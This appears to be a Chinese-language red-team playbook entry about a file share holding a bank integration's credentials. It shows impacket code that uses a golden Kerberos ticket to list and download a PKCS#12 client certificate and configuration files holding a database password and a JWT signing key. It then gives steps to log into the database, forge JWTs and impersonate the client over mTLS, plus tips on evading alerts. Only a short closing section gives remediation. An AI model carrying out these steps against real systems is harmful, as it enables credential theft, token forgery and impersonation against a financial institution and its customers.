# 文件服务器集成目录可读：Interbanking mTLS 客户端证书库 + 集成库/JWT 明文凭据

> 类别：info-leak / credential-exposure　严重度：high
> 入口：SMB 445，`\\<HOST>\D$\<SHARE_ROOT>\TI\<DEPT>\Web API <BANK> Hoy`
> 前提：具备该文件服务器读取权限的域身份（管理共享 D$），全程只读

## 0. 前置与边界

- 访问通道（PtH / 黄金票据 / SOCKS+本地 445 forwarder / SMBConnection 写法）属通用部分，见同主机条目：
  `smb-fileserver-dept-shares-pii-interface-exchange-bacula-fd`。本条不重复。
- 本例身份：krbtgt 黄金票据 ccache，`<DOMAIN>\<user>`（RID500）+ ExtraSid（部门安全组），
  `SMBConnection.kerberosLogin(..., useCache=True)` → LOGIN OK。
- 纪律：只 `listPath` / `getFile`，不写、不改、不删；凭据与客户数据脱敏后再落盘。

## 1. 定位目录（先列不拉）

```python
from impacket.smbconnection import SMBConnection
c = SMBConnection('<HOST>', '127.0.0.<n>', sess_port=445)
c.kerberosLogin('<user>', '', domain='<DOMAIN>', kdcHost='<KDC>', useCache=True)

base = r'\FileServer\Compartido-Areas\TI\Recuros de Informacion\Web API <BANK> Hoy'
for f in c.listPath('D$', base + r'\Documentacion\Web Service IB\*'):
    print(f.get_longname(), f.get_filesize())
```

观测（目录名保留原拼写，注意 `Recuros` 是现场拼写错误，逐段 list 比猜路径可靠）：

```
masventassa.p12                 3401
Cert Nuevo\masventassa.p12      3161
certs.zip                       7593
ruc_interbanking.p7b
cacert.p7b / cacert_intermedia.p7b
Web Service IB.zip              1668484
Pruebas WS RUC IB.zip           4708633
```

判据：同一目录下同时存在 `*.p12` + `*.p7b`（CA 链）+ `Web Service *.zip`（WSDL/示例/测试件）
→ 这是打包好的**机构间集成交付物**，不是普通运维文档。

## 2. 取 p12 并判定是否可用

```python
c.getFile('D$', base + r'\Documentacion\Web Service IB\masventassa.p12',
          open('m.p12', 'wb').write)
```

```bash
file m.p12                                        # → PKCS#12 data
openssl pkcs12 -in m.p12 -noout -passin pass:      # → Mac verify error: invalid password?
```

- `getFile` 必须给可写 callback（分块写文件），否则容易得到 0 字节空文件。
- 空口令报 `Mac verify error` 说明**容器带口令**：此时结论只能写到「已取得客户端证书/私钥容器与 CA 链」，
  不能宣称已掌握私钥。下一步在压缩包/文档/部署脚本里找 passphrase：

```bash
unzip -l 'Web Service IB.zip'
# 解出后 grep：passphrase / clave / pwd / password / .pfx / .p12
```

## 3. 源码配置：一次拿三类秘密

```python
c.getFile('D$', base + r'\Codigo Fuente\eBMV\eBMV.API\appsettings.json',
          open('appsettings.json','wb').write)      # 观测 745B
c.getFile('D$', base + r'\Codigo Fuente\eBMV\eBMV.IB\Web.config',
          open('Web.config','wb').write)
```

`appsettings.json`（观测形态，值已脱敏）：

```json
{
  "ConnectionStrings": {
    "db_eBMV": "Server=<DB_HOST>,<DB_PORT>;Database=<DB>;User Id=<DBUSER>;Password=<REDACTED>"
  },
  "Jwt": { "Key": "<REDACTED>" },
  "URL_WS_RUC_IB": "http://<WS_HOST>:<WS_PORT>//cuenta.asmx"
}
```

`Web.config`（观测形态，值已脱敏）：

```xml
<add key="snCertificate" value="<REDACTED_SERIAL>" />
<add key="canalId" value="<REDACTED_CANAL>" />
<!-- endpoint: https://<IB_HOST>/ruc/<VerifierBean> -->
<!-- security mode="Transport" clientCredentialType="Certificate" -->
```

判据：同一份配置里同时出现
① 生产数据库连接串（明文口令）② JWT 对称签名密钥 ③ 机构在外部渠道的 canalId/证书序列号
→ 三条独立利用线同时具备，不必再横向找入口。

## 4. 后续验证顺序（各线独立判据）

| 线 | 动作 | 成立判据 |
|---|---|---|
| 连集成库 | `sqlcmd -S <DB_HOST>,<DB_PORT> -U <DBUSER> -P '<REDACTED>' -l 10 -Q "SELECT DB_NAME(),SUSER_NAME(),IS_SRVROLEMEMBER('sysadmin')"` | 返回库名/登录名；只做 SELECT，先判权再取数 |
| JWT 伪造 | 用 `Jwt.Key` 对目标站现网令牌验签，再自签一枚同结构令牌打受保护接口 | 现网令牌验签通过 或 自签令牌被接受 |
| mTLS 冒充 | p12 解出后 `openssl s_client -connect <IB_HOST>:443 -cert c.pem -key k.pem` | `Verify return code: 0 (ok)` 后再发业务请求；私钥未解出时此线不成立 |

## 5. 证伪条件

- 该目录对当前身份 `listPath` 报 ACCESS_DENIED → 本条不成立（先确认用的是管理身份）。
- 目录里只有文档/PDF，没有 p12/p7b/源码配置 → 不构成凭据泄露。
- `appsettings.json` 里连接串为占位符或指向测试库 → 降级为配置泄露，不当生产凭据。

## 6. 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| getFile 得到 0 字节 | 未提供写回调 / 回调异常吞掉 | 用 `open(path,'wb').write` 作为 callback，校验字节数与 listPath 一致 |
| `openssl pkcs12` 报 Mac verify error | 容器带口令，不是损坏 | 在同目录 zip/脚本里找 passphrase；找不到就按"容器泄露"结论收口 |
| 部分子目录列不出 | 目录名拼写/空格差异（如 `Recuros`） | 逐段 listPath 取真实名字，别用通配猜 |
| 直接 `use D$` 失败 | 普通域账号 | 换域管/本地管理员哈希或票据 |
| 全量递归下载超时/告警 | 拉整树 | 只取配置与小容器，zip 按需，先 size+mtime 打点 |

## 7. 处置建议

轮换集成库口令与 JWT 签名密钥、吊销并重签 p12、把工程交付物移出宽权限共享、
对该共享做读访问审计（谁读过 Documentacion / Codigo Fuente）。